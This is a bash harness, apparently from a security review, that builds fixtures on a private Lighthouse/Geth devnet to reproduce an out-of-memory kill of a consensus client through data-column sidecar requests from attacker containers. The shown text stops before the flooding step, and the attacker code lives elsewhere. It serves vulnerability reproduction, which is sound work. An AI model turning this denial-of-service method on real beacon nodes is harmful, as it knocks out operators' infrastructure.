#!/usr/bin/env bash
set -euo pipefail

OOM_ACKNOWLEDGEMENT="I_ACCEPT_LOCAL_OOM"
FIXTURE_PRIVATE_KEYS=(
  "0x0000000000000000000000000000000000000000000000000000000000000001"
  "0x0000000000000000000000000000000000000000000000000000000000000002"
  "0x0000000000000000000000000000000000000000000000000000000000000003"
  "0x0000000000000000000000000000000000000000000000000000000000000004"
)
FIXTURE_SENDERS=(
  "0x7E5F4552091A69125d5DfCb7b8C2659029395Bdf"
  "0x2B5AD5c4795c026514f8317c7a215E218DcCD6cF"
  "0x6813Eb9362372EEF6200f3b1dbC3f819671cBA69"
  "0x1efF47bc3a10a45D4B230B5d10E37751FE6AA718"
)

validate_ack() {
  if [[ "${1:-}" != "$OOM_ACKNOWLEDGEMENT" ]]; then
    echo "[error] this command intentionally OOM-kills a local Lighthouse container" >&2
    echo "[error] re-run with FEF071_OOM_ACK=$OOM_ACKNOWLEDGEMENT" >&2
    return 2
  fi
}

public_port_from_json() {
  jq -r --arg name "$2" '.public_ports[$name].number // empty' "$1"
}

private_port_from_json() {
  jq -r --arg name "$2" '.ports[$name].number // empty' "$1"
}

container_network_endpoint() {
  jq -r '
    .[0].NetworkSettings.Networks
    | to_entries
    | map(select(.value.IPAddress != ""))
    | if length == 1 then "\(.[0].key) \(.[0].value.IPAddress)" else empty end
  ' "$1"
}

extract_custody_columns() {
  grep -oE 'data_column_sidecar_[0-9]+' "$1" |
    sed 's/.*_//' |
    sort -n -u
}

extract_beacon_topic() {
  grep -oE '/eth2/[0-9a-fA-F]{8}/beacon_block/ssz_snappy' "$1" | tail -1
}

default_peer_count() {
  local memory_gib="$1"
  local peers=$((memory_gib * 2))
  if (( peers < 8 )); then
    peers=8
  elif (( peers > 64 )); then
    peers=64
  fi
  printf '%s\n' "$peers"
}

oom_verdict() {
  local inspect_json="$1"
  local target_curl_exit="$2"
  local control_curl_exit="$3"
  local sent_count="$4"
  local status exit_code oom
  status="$(jq -r '.[0].State.Status // "missing"' "$inspect_json")"
  exit_code="$(jq -r '.[0].State.ExitCode // -1' "$inspect_json")"
  oom="$(jq -r '.[0].State.OOMKilled // false' "$inspect_json")"
  if [[ "$status" == "exited" && "$exit_code" == "137" && "$oom" == "true" && "$target_curl_exit" != "0" && "$control_curl_exit" == "0" && "$sent_count" =~ ^[1-9][0-9]*$ ]]; then
    printf 'PASS\n'
  else
    printf 'FAIL\n'
  fi
}

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CONFIG="${CONFIG:-$SCRIPT_DIR/network_params.yaml}"
ETHEREUM_PACKAGE="${ETHEREUM_PACKAGE:-github.com/ethpandaops/ethereum-package@6.0.0}"
TARGET_SERVICE="cl-2-lighthouse-geth"
CONTROL_SERVICE="cl-1-lighthouse-geth"
CONTROL_EL_SERVICE="el-1-geth-lighthouse"
CONTROL_VC_SERVICE="vc-1-geth-lighthouse"
SERVICES=("$TARGET_SERVICE" "$CONTROL_SERVICE" "$CONTROL_EL_SERVICE" "$CONTROL_VC_SERVICE")

STARTED=0
TARGET_CONTAINER_ID=""
CONTROL_CONTAINER_ID=""
TARGET_HTTP_PORT=""
TARGET_METRICS_PORT=""
TARGET_P2P_PORT=""
TARGET_P2P_PRIVATE_PORT=""
CONTROL_HTTP_PORT=""
CONTROL_METRICS_PORT=""
CONTROL_EL_HTTP_PORT=""
SAMPLER_PID=""
CGROUP_SAMPLER_PID=""
TARGET_CGROUP_DIR=""
ATTACK_CONTAINER_IDS=()
ATTACK_EXEC_PIDS=()
ATTACKER_IMAGE=""
ATTACKER_IMAGE_CREATED=0
OUT_DIR="${OUT_DIR:-}"
ENCLAVE_NAME="${ENCLAVE_NAME:-}"

timestamp() {
  date -u +%Y-%m-%dT%H:%M:%SZ
}

container_for_service() {
  docker ps -a \
    --filter "label=com.kurtosistech.enclave-name=$ENCLAVE_NAME" \
    --filter "label=com.kurtosistech.id=$1" \
    --format '{{.ID}}' | awk 'NR == 1 { print; exit }'
}

inspect_service() {
  local service="$1"
  local suffix="$2"
  kurtosis service inspect "$ENCLAVE_NAME" "$service" -o json > "$OUT_DIR/services/${service}-${suffix}.json"
}

refresh_ports() {
  local suffix="$1"
  inspect_service "$TARGET_SERVICE" "$suffix"
  inspect_service "$CONTROL_SERVICE" "$suffix"
  inspect_service "$CONTROL_EL_SERVICE" "$suffix"
  TARGET_HTTP_PORT="$(public_port_from_json "$OUT_DIR/services/${TARGET_SERVICE}-${suffix}.json" http)"
  TARGET_METRICS_PORT="$(public_port_from_json "$OUT_DIR/services/${TARGET_SERVICE}-${suffix}.json" metrics)"
  TARGET_P2P_PORT="$(public_port_from_json "$OUT_DIR/services/${TARGET_SERVICE}-${suffix}.json" tcp-discovery)"
  TARGET_P2P_PRIVATE_PORT="$(private_port_from_json "$OUT_DIR/services/${TARGET_SERVICE}-${suffix}.json" tcp-discovery)"
  CONTROL_HTTP_PORT="$(public_port_from_json "$OUT_DIR/services/${CONTROL_SERVICE}-${suffix}.json" http)"
  CONTROL_METRICS_PORT="$(public_port_from_json "$OUT_DIR/services/${CONTROL_SERVICE}-${suffix}.json" metrics)"
  CONTROL_EL_HTTP_PORT="$(public_port_from_json "$OUT_DIR/services/${CONTROL_EL_SERVICE}-${suffix}.json" rpc)"
  if [[ -z "$TARGET_HTTP_PORT" || -z "$TARGET_METRICS_PORT" || -z "$TARGET_P2P_PORT" || -z "$TARGET_P2P_PRIVATE_PORT" || -z "$CONTROL_HTTP_PORT" || -z "$CONTROL_EL_HTTP_PORT" ]]; then
    echo "[error] failed to discover one or more Kurtosis ports" >&2
    return 1
  fi
}

wait_for_url() {
  local url="$1"
  local output="$2"
  local attempts="${3:-180}"
  for ((attempt = 1; attempt <= attempts; attempt++)); do
    if curl -fsS --max-time 5 "$url" > "$output" 2> "$output.stderr"; then
      return 0
    fi
    sleep 1
  done
  echo "[error] URL did not become ready: $url" >&2
  return 1
}

capture_url_exit() {
  local url="$1"
  local output="$2"
  local status=0
  curl -fsS --max-time 5 "$url" > "$output" 2> "$output.stderr" || status=$?
  printf '%s\n' "$status" > "$output.curl-exit"
  return 0
}

wait_for_equal_heads() {
  local consecutive=0
  local observed_advance=0
  local last_equal_slot=-1
  local target_root control_root target_slot control_slot
  for ((attempt = 1; attempt <= 180; attempt++)); do
    if curl -fsS --max-time 5 "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/headers/head" > "$OUT_DIR/snapshots/sync-target.json" 2>/dev/null &&
      curl -fsS --max-time 5 "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" > "$OUT_DIR/snapshots/sync-control.json" 2>/dev/null; then
      target_root="$(jq -r '.data.root // empty' "$OUT_DIR/snapshots/sync-target.json")"
      control_root="$(jq -r '.data.root // empty' "$OUT_DIR/snapshots/sync-control.json")"
      target_slot="$(jq -r '.data.header.message.slot // 0' "$OUT_DIR/snapshots/sync-target.json")"
      control_slot="$(jq -r '.data.header.message.slot // 0' "$OUT_DIR/snapshots/sync-control.json")"
      if [[ -n "$target_root" && "$target_root" == "$control_root" && "$target_slot" == "$control_slot" && "$target_slot" =~ ^[0-9]+$ && "$target_slot" -ge 2 ]]; then
        if (( last_equal_slot >= 0 && target_slot > last_equal_slot )); then
          observed_advance=1
        fi
        last_equal_slot="$target_slot"
        consecutive=$((consecutive + 1))
        if (( consecutive >= 3 && observed_advance == 1 )); then
          return 0
        fi
      else
        consecutive=0
      fi
    fi
    sleep 2
  done
  echo "[error] target and control did not maintain equal advancing heads" >&2
  return 1
}

wait_for_new_slot() {
  local old_slot new_slot
  old_slot="$(curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" | jq -r '.data.header.message.slot | tonumber')"
  for ((attempt = 1; attempt <= 120; attempt++)); do
    new_slot="$(curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" | jq -r '.data.header.message.slot | tonumber')"
    if (( new_slot > old_slot )); then
      return 0
    fi
    sleep 0.25
  done
  echo "[error] control head did not advance before fixture submission" >&2
  return 1
}

find_beacon_block_for_execution_hash() {
  local execution_hash="$1"
  local output="$2"
  local head_slot min_slot slot candidate
  head_slot="$(curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" | jq -r '.data.header.message.slot | tonumber')"
  min_slot=$((head_slot > 24 ? head_slot - 24 : 0))
  for ((slot = head_slot; slot >= min_slot; slot--)); do
    if curl -fsS --max-time 5 "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v2/beacon/blocks/${slot}" > "$output" 2>/dev/null; then
      candidate="$(jq -r '.data.message.body.execution_payload.block_hash // empty' "$output")"
      if [[ "${candidate,,}" == "${execution_hash,,}" ]]; then
        printf '%s\n' "$slot"
        return 0
      fi
    fi
  done
  return 1
}

submit_blob_transactions() {
  local rpc_url="$1"
  local fixture_attempt="$2"
  local tx_index blob_path pid tx_failure=0
  local nonces=()
  local tx_pids=()
  for tx_index in 0 1 2 3; do
    nonces+=("$(cast nonce "${FIXTURE_SENDERS[$tx_index]}" --rpc-url "$rpc_url")")
  done
  for tx_index in 0 1 2 3; do
    blob_path="$OUT_DIR/fixture/blob-6.bin"
    if (( tx_index == 3 )); then
      blob_path="$OUT_DIR/fixture/blob-3.bin"
    fi
    (
      cast send "${FIXTURE_SENDERS[$tx_index]}" \
        --rpc-url "$rpc_url" \
        --private-key "${FIXTURE_PRIVATE_KEYS[$tx_index]}" \
        --nonce "${nonces[$tx_index]}" \
        --blob-gas-price "${FIXTURE_BLOB_GAS_PRICE:-1000000000000}" \
        --blob --path "$blob_path" --async
    ) > "$OUT_DIR/fixture/attempt-${fixture_attempt}-tx-${tx_index}.hash" \
      2> "$OUT_DIR/fixture/attempt-${fixture_attempt}-tx-${tx_index}.stderr" &
    tx_pids+=("$!")
  done
  for pid in "${tx_pids[@]}"; do
    wait "$pid" || tx_failure=1
  done
  (( tx_failure == 0 ))
}

create_blob_fixture() {
  local wait_before_submit="${1:-true}"
  local rpc_url="http://127.0.0.1:${CONTROL_EL_HTTP_PORT}"
  local tx_hash receipt block_hash unique_hashes beacon_slot blob_count root
  truncate -s 750000 "$OUT_DIR/fixture/blob-6.bin"
  truncate -s 370000 "$OUT_DIR/fixture/blob-3.bin"

  for ((fixture_attempt = 1; fixture_attempt <= 3; fixture_attempt++)); do
    echo "[info] fixture attempt $fixture_attempt: submitting 6+6+6+3 blobs"
    if [[ "$wait_before_submit" == "true" ]]; then
      wait_for_new_slot
    fi
    local tx_failure=0
    if ! submit_blob_transactions "$rpc_url" "$fixture_attempt"; then
      tx_failure=1
      echo "[warn] one or more blob transactions failed to submit" >&2
      continue
    fi

    for tx_index in 0 1 2 3; do
      tx_hash="$(grep -oE '0x[0-9a-fA-F]{64}' "$OUT_DIR/fixture/attempt-${fixture_attempt}-tx-${tx_index}.hash" | tail -1)"
      if [[ -z "$tx_hash" ]]; then
        tx_failure=1
        break
      fi
      for ((receipt_attempt = 1; receipt_attempt <= 90; receipt_attempt++)); do
        if cast receipt "$tx_hash" --rpc-url "$rpc_url" --json > "$OUT_DIR/fixture/attempt-${fixture_attempt}-receipt-${tx_index}.json" 2>/dev/null; then
          break
        fi
        sleep 1
      done
      if [[ ! -s "$OUT_DIR/fixture/attempt-${fixture_attempt}-receipt-${tx_index}.json" ]]; then
        tx_failure=1
        break
      fi
    done
    if (( tx_failure != 0 )); then
      echo "[warn] fixture receipts were incomplete" >&2
      continue
    fi

    unique_hashes="$(jq -r '.blockHash // .block_hash // empty' "$OUT_DIR/fixture/attempt-${fixture_attempt}-receipt-"*.json | tr '[:upper:]' '[:lower:]' | sort -u)"
    if [[ "$(printf '%s\n' "$unique_hashes" | sed '/^$/d' | wc -l | tr -d ' ')" != "1" ]]; then
      echo "[warn] blob transactions landed in different execution blocks; retrying" >&2
      continue
    fi
    block_hash="$(printf '%s\n' "$unique_hashes" | sed '/^$/d' | head -1)"
    beacon_slot=""
    for ((lookup_attempt = 1; lookup_attempt <= 30; lookup_attempt++)); do
      beacon_slot="$(find_beacon_block_for_execution_hash "$block_hash" "$OUT_DIR/fixture/attempt-${fixture_attempt}-beacon-block.json" || true)"
      [[ -n "$beacon_slot" ]] && break
      sleep 1
    done
    if [[ -z "$beacon_slot" ]]; then
      echo "[warn] could not map execution block to a beacon slot; retrying" >&2
      continue
    fi
    blob_count="$(jq -r '.data.message.body.blob_kzg_commitments | length' "$OUT_DIR/fixture/attempt-${fixture_attempt}-beacon-block.json")"
    if [[ "$blob_count" != "21" ]]; then
      echo "[warn] shared block contained $blob_count blobs instead of 21; retrying" >&2
      continue
    fi
    curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/${beacon_slot}" > "$OUT_DIR/fixture/beacon-header.json"
    root="$(jq -r '.data.root // empty' "$OUT_DIR/fixture/beacon-header.json")"
    if [[ ! "$root" =~ ^0x[0-9a-fA-F]{64}$ ]]; then
      echo "[warn] fixture beacon root was invalid; retrying" >&2
      continue
    fi
    FIXTURE_ROOT="$root"
    FIXTURE_SLOT="$beacon_slot"
    FIXTURE_EXECUTION_HASH="$block_hash"
    FIXTURE_BLOB_COUNT="$blob_count"
    jq -n \
      --arg root "$FIXTURE_ROOT" \
      --arg execution_hash "$FIXTURE_EXECUTION_HASH" \
      --argjson slot "$FIXTURE_SLOT" \
      --argjson blobs "$FIXTURE_BLOB_COUNT" \
      '{beacon_root:$root,beacon_slot:$slot,execution_hash:$execution_hash,blob_count:$blobs}' \
      > "$OUT_DIR/fixture/fixture.json"
    return 0
  done
  echo "[error] failed to create one shared 21-blob execution block after three attempts" >&2
  return 1
}

# Fill the ByRange window with independently canonical 21-blob blocks. The first
# block remains the ByRoot input; extra blocks only increase real ByRange output.
create_range_fixtures() {
  local extra_blocks="${RANGE_EXTRA_BLOCKS:-0}"
  local primary_out_dir="$OUT_DIR"
  local primary_slot="$FIXTURE_SLOT"
  local block_index extra_dir extra_slot

  jq -c . "$primary_out_dir/fixture/fixture.json" > "$primary_out_dir/fixture/range-blocks.ndjson"
  for ((block_index = 1; block_index <= extra_blocks; block_index++)); do
    extra_dir="$primary_out_dir/range-blocks/$(printf '%03d' "$block_index")"
    mkdir -p "$extra_dir/fixture"
    # Keep the first block's global root and slot for the sender's ByRoot and
    # ByRange requests. Only the subprocess uses the per-block evidence path.
    # The previous fixture has already been confirmed in the current head.
    # Submit immediately so this batch can land in the next slot instead of
    # waiting one slot and landing in the slot after that.
    (OUT_DIR="$extra_dir"; create_blob_fixture false)
    extra_slot="$(jq -r '.beacon_slot' "$extra_dir/fixture/fixture.json")"
    if (( extra_slot - primary_slot >= 128 )); then
      echo "[warn] extra block at slot $extra_slot is outside the 128-slot ByRange window" >&2
      break
    fi
    jq -c . "$extra_dir/fixture/fixture.json" >> "$primary_out_dir/fixture/range-blocks.ndjson"
    echo "[info] ByRange fixture blocks: $((block_index + 1)) at slot $extra_slot"
  done
}

find_available_column() {
  local http_port="$1"
  local columns_file="$2"
  local phase="$3"
  local column response
  while read -r column; do
    [[ -z "$column" ]] && continue
    response="$OUT_DIR/fixture/${phase}-column-${column}.json"
    if curl -fsS --max-time 20 \
      "http://127.0.0.1:${http_port}/eth/v1/debug/beacon/data_column_sidecars/${FIXTURE_ROOT}?indices=${column}" \
      > "$response" 2> "$response.stderr" &&
      [[ "$(jq -r '.data | length' "$response")" == "1" ]]; then
      printf '%s\n' "$column"
      return 0
    fi
  done < "$columns_file"
  return 1
}

sample_resources() {
  while [[ ! -e "$OUT_DIR/stop-sampler" ]]; do
    docker stats --no-stream \
      --format '{"name":"{{.Name}}","memory":"{{.MemUsage}}","cpu":"{{.CPUPerc}}","pids":"{{.PIDs}}"}' \
      "$TARGET_CONTAINER_ID" "$CONTROL_CONTAINER_ID" 2>/dev/null |
      jq -s -c --arg time "$(timestamp)" '{time:$time,containers:.}' >> "$OUT_DIR/resources.ndjson" || true
    sleep 0.25
  done
}

sample_cgroup_memory() {
  sudo bash -c '
    set -eu
    cgroup_dir="$1"
    stop_file="$2"
    while [[ ! -e "$stop_file" ]]; do
      now="$(date -u +%Y-%m-%dT%H:%M:%S.%NZ)"
      current="$(<"$cgroup_dir/memory.current")"
      peak="$(<"$cgroup_dir/memory.peak")"
      printf "{\"time\":\"%s\",\"memory_current_bytes\":%s,\"memory_peak_bytes\":%s}\n" "$now" "$current" "$peak"
      sleep 0.05
    done
  ' bash "$TARGET_CGROUP_DIR" "$OUT_DIR/stop-cgroup-sampler" > "$OUT_DIR/cgroup-memory.ndjson" &
  CGROUP_SAMPLER_PID=$!
}

collect_evidence() {
  set +e
  [[ -z "$OUT_DIR" ]] && return
  if [[ "$STARTED" == "1" ]]; then
    kurtosis enclave inspect --full-uuids "$ENCLAVE_NAME" > "$OUT_DIR/kurtosis-inspect-final.txt" 2>&1
    for service in "${SERVICES[@]}"; do
      kurtosis service logs --all "$ENCLAVE_NAME" "$service" > "$OUT_DIR/logs/${service}.log" 2>&1
      local container_id
      container_id="$(container_for_service "$service")"
      if [[ -n "$container_id" ]]; then
        docker inspect "$container_id" > "$OUT_DIR/services/${service}-docker-inspect-final.json" 2>&1
        docker logs "$container_id" > "$OUT_DIR/logs/${service}-docker.log" 2>&1
      fi
    done
  fi
  return 0
}

finalize_attack_containers() {
  local peer container_id
  if (( ${#ATTACK_CONTAINER_IDS[@]} == 0 )); then
    return 0
  fi
  for ((peer = 1; peer <= ${#ATTACK_CONTAINER_IDS[@]}; peer++)); do
    container_id="${ATTACK_CONTAINER_IDS[$((peer - 1))]}"
    docker inspect "$container_id" \
      > "$OUT_DIR/attackers/peer-${peer}.container-at-verdict.json" 2>&1 || true
  done
  docker stop --time 1 "${ATTACK_CONTAINER_IDS[@]}" >/dev/null 2>&1 || true
  for pid in "${ATTACK_EXEC_PIDS[@]}"; do
    wait "$pid" 2>/dev/null || true
  done
  ATTACK_EXEC_PIDS=()
  for ((peer = 1; peer <= ${#ATTACK_CONTAINER_IDS[@]}; peer++)); do
    container_id="${ATTACK_CONTAINER_IDS[$((peer - 1))]}"
    docker inspect "$container_id" \
      > "$OUT_DIR/attackers/peer-${peer}.container-final.json" 2>&1 || true
  done
  docker rm -f "${ATTACK_CONTAINER_IDS[@]}" >/dev/null 2>&1 || true
  ATTACK_CONTAINER_IDS=()
}

cleanup() {
  local exit_code=$?
  trap - EXIT INT TERM
  set +e
  if [[ -n "$OUT_DIR" ]]; then
    touch "$OUT_DIR/stop-sampler"
  fi
  if [[ -n "$SAMPLER_PID" ]]; then
    wait "$SAMPLER_PID" 2>/dev/null
  fi
  if [[ -n "$OUT_DIR" ]]; then
    touch "$OUT_DIR/stop-cgroup-sampler"
  fi
  if [[ -n "$CGROUP_SAMPLER_PID" ]]; then
    wait "$CGROUP_SAMPLER_PID" 2>/dev/null
  fi
  finalize_attack_containers
  collect_evidence
  if [[ "$STARTED" == "1" && "${KEEP_ENCLAVE:-0}" != "1" ]]; then
    kurtosis enclave rm -f "$ENCLAVE_NAME" > "$OUT_DIR/kurtosis-cleanup.txt" 2>&1
    echo "[info] removed enclave $ENCLAVE_NAME"
  elif [[ "$STARTED" == "1" ]]; then
    echo "[info] KEEP_ENCLAVE=1; enclave retained: $ENCLAVE_NAME"
  fi
  if [[ "$ATTACKER_IMAGE_CREATED" == "1" && -n "$ATTACKER_IMAGE" ]]; then
    docker image rm "$ATTACKER_IMAGE" >/dev/null 2>&1 || true
  fi
  if [[ -n "$OUT_DIR" ]]; then
    printf '%s\n' "$exit_code" > "$OUT_DIR/script-exit-code.txt"
  fi
  exit "$exit_code"
}

main() {
  validate_ack "${FEF071_OOM_ACK:-}"

  local target_memory_gib="${TARGET_MEMORY_GIB:-4}"
  local peer_count="${PEER_COUNT:-$(default_peer_count "$target_memory_gib")}"
  local hold_seconds="${HOLD_SECONDS:-180}"
  local request_profile="${REQUEST_PROFILE:-mixed4}"
  local range_extra_blocks="${RANGE_EXTRA_BLOCKS:-127}"
  local watch_seconds="${WATCH_SECONDS:-45}"
  local slow_read_interval_ms="${SLOW_READ_INTERVAL_MS:-0}"
  local slow_read_bytes="${SLOW_READ_BYTES:-0}"
  local second_pair_delay_ms="${SECOND_PAIR_DELAY_MS:-0}"
  local peer_start_spacing_ms="${PEER_START_SPACING_MS:-0}"
  local cl_memory_limit_bytes="${CL_MEMORY_LIMIT_BYTES:-0}"
  local docker_reserve_gib="${DOCKER_RESERVE_GIB:-4}"
  local run_id="${RUN_ID:-$(date -u +%Y%m%dT%H%M%SZ)}"
  local run_id_lower
  run_id_lower="$(printf '%s' "$run_id" | tr '[:upper:]' '[:lower:]' | tr -cd 'a-z0-9-')"
  ENCLAVE_NAME="${ENCLAVE_NAME:-fef071-review-${run_id_lower}}"
  OUT_DIR="${OUT_DIR:-$SCRIPT_DIR/runs/$run_id}"
  ATTACKER_IMAGE="fef071-reviewer-attacker:${run_id_lower}"

  if [[ ! "$target_memory_gib" =~ ^[1-9][0-9]*$ ]] || (( target_memory_gib < 2 || target_memory_gib > 64 )); then
    echo "[error] TARGET_MEMORY_GIB must be in 2..64" >&2
    return 2
  fi
  if [[ ! "$peer_count" =~ ^[1-9][0-9]*$ ]] || (( peer_count > 64 )); then
    echo "[error] PEER_COUNT must be in 1..64" >&2
    return 2
  fi
  if [[ ! "$hold_seconds" =~ ^[1-9][0-9]*$ ]] || (( hold_seconds > 600 )); then
    echo "[error] HOLD_SECONDS must be in 1..600" >&2
    return 2
  fi
  if [[ "$request_profile" != "mixed4" && "$request_profile" != "root4" ]]; then
    echo "[error] REQUEST_PROFILE must be mixed4 or root4" >&2
    return 2
  fi
  if [[ ! "$range_extra_blocks" =~ ^[0-9]+$ ]] || (( range_extra_blocks > 127 )); then
    echo "[error] RANGE_EXTRA_BLOCKS must be in 0..127" >&2
    return 2
  fi
  if [[ ! "$watch_seconds" =~ ^[1-9][0-9]*$ ]] || (( watch_seconds > 180 )); then
    echo "[error] WATCH_SECONDS must be in 1..180" >&2
    return 2
  fi
  if [[ ! "$slow_read_interval_ms" =~ ^[0-9]+$ ]] || (( slow_read_interval_ms > 30000 )); then
    echo "[error] SLOW_READ_INTERVAL_MS must be in 0..30000" >&2
    return 2
  fi
  if [[ ! "$slow_read_bytes" =~ ^[0-9]+$ ]] || (( slow_read_bytes > 4194304 )); then
    echo "[error] SLOW_READ_BYTES must be in 0..4194304" >&2
    return 2
  fi
  if [[ ! "$second_pair_delay_ms" =~ ^[0-9]+$ ]] || (( second_pair_delay_ms > 20000 )); then
    echo "[error] SECOND_PAIR_DELAY_MS must be in 0..20000" >&2
    return 2
  fi
  if [[ ! "$peer_start_spacing_ms" =~ ^[0-9]+$ ]] || (( peer_start_spacing_ms > 5000 )); then
    echo "[error] PEER_START_SPACING_MS must be in 0..5000" >&2
    return 2
  fi
  if [[ ! "$cl_memory_limit_bytes" =~ ^[0-9]+$ ]] || (( cl_memory_limit_bytes > 32000000000 )); then
    echo "[error] CL_MEMORY_LIMIT_BYTES must be in 0..32000000000" >&2
    return 2
  fi
  if [[ -e "$OUT_DIR" ]]; then
    echo "[error] refusing to overwrite evidence directory: $OUT_DIR" >&2
    return 3
  fi
  mkdir -p "$OUT_DIR/services" "$OUT_DIR/logs" "$OUT_DIR/snapshots" "$OUT_DIR/fixture" "$OUT_DIR/attackers"

  for command in kurtosis docker curl jq awk grep sed sort cast truncate; do
    if ! command -v "$command" >/dev/null 2>&1; then
      echo "[error] missing prerequisite: $command" >&2
      return 2
    fi
  done
  local docker_memory_bytes target_memory_bytes reserve_bytes
  docker_memory_bytes="$(docker info --format '{{.MemTotal}}')"
  if [[ "$target_memory_gib" != "32" ]]; then
    echo "[error] this run requires the EIP-7870 32 GB combined EL+CL limit" >&2
    return 2
  fi
  target_memory_bytes=32000000000
  reserve_bytes="$((docker_reserve_gib * 1024 * 1024 * 1024))"
  if [[ ! "$docker_memory_bytes" =~ ^[1-9][0-9]*$ ]] || (( target_memory_bytes + reserve_bytes > docker_memory_bytes )); then
    echo "[error] Docker needs target cap ${target_memory_gib} GiB plus ${docker_reserve_gib} GiB reserve; available bytes: $docker_memory_bytes" >&2
    return 2
  fi

  trap cleanup EXIT INT TERM
  cp "$CONFIG" "$OUT_DIR/network_params.yaml"
  printf '%s\n' "$ETHEREUM_PACKAGE" > "$OUT_DIR/ethereum-package-ref.txt"
  jq -n \
    --arg enclave "$ENCLAVE_NAME" \
    --argjson docker_memory "$docker_memory_bytes" \
    --argjson target_memory "$target_memory_bytes" \
    --argjson peers "$peer_count" \
    --argjson hold "$hold_seconds" \
    --arg profile "$request_profile" --argjson watch "$watch_seconds" \
    --argjson range_extra_blocks "$range_extra_blocks" \
    --argjson second_pair_delay_ms "$second_pair_delay_ms" \
    --argjson peer_start_spacing_ms "$peer_start_spacing_ms" \
    --argjson cl_memory_limit_bytes "$cl_memory_limit_bytes" \
    '{enclave:$enclave,docker_memory_bytes:$docker_memory,target_memory_bytes:$target_memory,peer_count:$peers,hold_seconds:$hold,request_profile:$profile,watch_seconds:$watch,range_extra_blocks:$range_extra_blocks,second_pair_delay_ms:$second_pair_delay_ms,peer_start_spacing_ms:$peer_start_spacing_ms,cl_memory_limit_bytes:$cl_memory_limit_bytes}' \
    > "$OUT_DIR/run.json"

  echo "[info] building the locked attacker container from source"
  docker build --pull --tag "$ATTACKER_IMAGE" "$SCRIPT_DIR/attacker" 2>&1 | tee "$OUT_DIR/attacker-image-build.log"
  ATTACKER_IMAGE_CREATED=1
  docker image inspect "$ATTACKER_IMAGE" > "$OUT_DIR/attacker-image.json"

  if ! kurtosis enclave inspect "$ENCLAVE_NAME" >/dev/null 2>&1; then
    echo "[error] prepared private enclave not found: $ENCLAVE_NAME" >&2
    return 3
  fi
  echo "[info] using prepared private Lighthouse/Geth devnet: $ENCLAVE_NAME"
  STARTED=1
  if [[ -n "${DEVNET_LAUNCH_LOG:-}" && -f "$DEVNET_LAUNCH_LOG" ]]; then
    cp "$DEVNET_LAUNCH_LOG" "$OUT_DIR/kurtosis-run.log"
  fi
  kurtosis enclave inspect --full-uuids "$ENCLAVE_NAME" > "$OUT_DIR/kurtosis-inspect-initial.txt"
  refresh_ports initial
  TARGET_CONTAINER_ID="$(container_for_service "$TARGET_SERVICE")"
  CONTROL_CONTAINER_ID="$(container_for_service "$CONTROL_SERVICE")"
  if [[ -z "$TARGET_CONTAINER_ID" || -z "$CONTROL_CONTAINER_ID" ]]; then
    echo "[error] failed to resolve target/control containers from Kurtosis labels" >&2
    return 4
  fi

  wait_for_url "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/node/identity" "$OUT_DIR/snapshots/target-identity-initial.json"
  wait_for_url "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/node/identity" "$OUT_DIR/snapshots/control-identity-initial.json"
  if [[ "${DIAG_ALLOW_STALLED:-0}" == "1" ]]; then
    echo "[diagnostic] bypassing advancing-head gate after Codespace suspension; this run is for response delivery only"
    curl -fsS "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/node/syncing" > "$OUT_DIR/snapshots/target-syncing-initial.json"
    curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/node/syncing" > "$OUT_DIR/snapshots/control-syncing-initial.json"
  else
    wait_for_equal_heads
    echo "[info] ordinary target and producer are synchronized"
  fi

  if [[ -n "${REUSE_FIXTURE_DIR:-}" ]]; then
    for fixture_file in fixture.json range-blocks.ndjson; do
      if [[ ! -s "$REUSE_FIXTURE_DIR/fixture/$fixture_file" ]]; then
        echo "[error] reuse fixture missing $fixture_file" >&2
        return 5
      fi
      cp "$REUSE_FIXTURE_DIR/fixture/$fixture_file" "$OUT_DIR/fixture/$fixture_file"
    done
    local expected_reused_blocks="${EXPECTED_REUSED_BLOCKS:-128}"
    if [[ "$(wc -l < "$OUT_DIR/fixture/range-blocks.ndjson" | tr -d ' ')" != "$expected_reused_blocks" ]]; then
      echo "[error] reused fixture does not have exactly $expected_reused_blocks recorded blocks" >&2
      return 5
    fi
    FIXTURE_ROOT="$(jq -r '.beacon_root' "$OUT_DIR/fixture/fixture.json")"
    FIXTURE_SLOT="$(jq -r '.beacon_slot' "$OUT_DIR/fixture/fixture.json")"
    FIXTURE_EXECUTION_HASH="$(jq -r '.execution_hash' "$OUT_DIR/fixture/fixture.json")"
    FIXTURE_BLOB_COUNT="$(jq -r '.blob_count' "$OUT_DIR/fixture/fixture.json")"
    printf '%s\n' "$REUSE_FIXTURE_DIR" > "$OUT_DIR/fixture/reused-from.txt"
    echo "[info] reusing $expected_reused_blocks recorded blocks in a 128-slot window: root=$FIXTURE_ROOT slot=$FIXTURE_SLOT"
  else
    create_blob_fixture
    echo "[info] retained 21-blob fixture: root=$FIXTURE_ROOT slot=$FIXTURE_SLOT"
    create_range_fixtures
  fi
  local dense_blocks
  dense_blocks="$(jq -s '[.[] | select(.blob_count == 21)] | length' "$OUT_DIR/fixture/range-blocks.ndjson")"
  if (( dense_blocks < 126 )); then
    echo "[error] only $dense_blocks retained 21-blob blocks; this replay needs at least 126 in the 128-slot window" >&2
    return 5
  fi
  jq --argjson dense_blocks "$dense_blocks" '. + {dense_21_blob_blocks:$dense_blocks}' \
    "$OUT_DIR/run.json" > "$OUT_DIR/run.json.tmp"
  mv "$OUT_DIR/run.json.tmp" "$OUT_DIR/run.json"
  echo "[info] verified $dense_blocks retained 21-blob blocks in the request window"
  wait_for_url "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/headers/${FIXTURE_ROOT}" "$OUT_DIR/fixture/target-header-before-restart.json" 120

